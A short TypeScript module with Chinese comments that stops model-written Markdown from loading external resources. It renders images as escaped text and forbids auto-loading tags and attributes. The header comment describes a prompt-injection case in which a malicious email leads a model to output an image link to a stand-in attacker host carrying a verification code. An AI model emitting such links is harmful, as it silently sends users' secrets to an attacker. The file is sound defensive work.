/**
 * 模型写的 Markdown 不能自动加载任何外部资源：恶意邮件可以诱导模型输出
 * `![](https://evil.example/?d=<验证码>)`，浏览器一渲染就把内容发出去了，用户不用点击。
 * 图片在生成 HTML 时就换成文字，页面里不会出现 <img>；普通链接要点击才会访问，照常保留。
 */

const escapeHtml = (s: string) => s.replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' })[c]!);

/** XMarkdown 的 config（传给 marked）：行内、引用式、链接里的图片都走这个渲染函数，流式输出时也一样 */
export const textImages = (label: (alt: string) => string) => ({
  renderer: { image: ({ text }: { text: string }) => escapeHtml(label(text.trim())) },
});

/** 第二道防线：会自动发请求的标签和属性，清洗 HTML 时一律去掉 */
export const NO_AUTOLOAD = {
  FORBID_TAGS: ['img', 'picture', 'source', 'video', 'audio', 'track', 'svg', 'math', 'style', 'link', 'iframe', 'object', 'embed'],
  FORBID_ATTR: ['style', 'src', 'srcset', 'poster', 'background'],
};
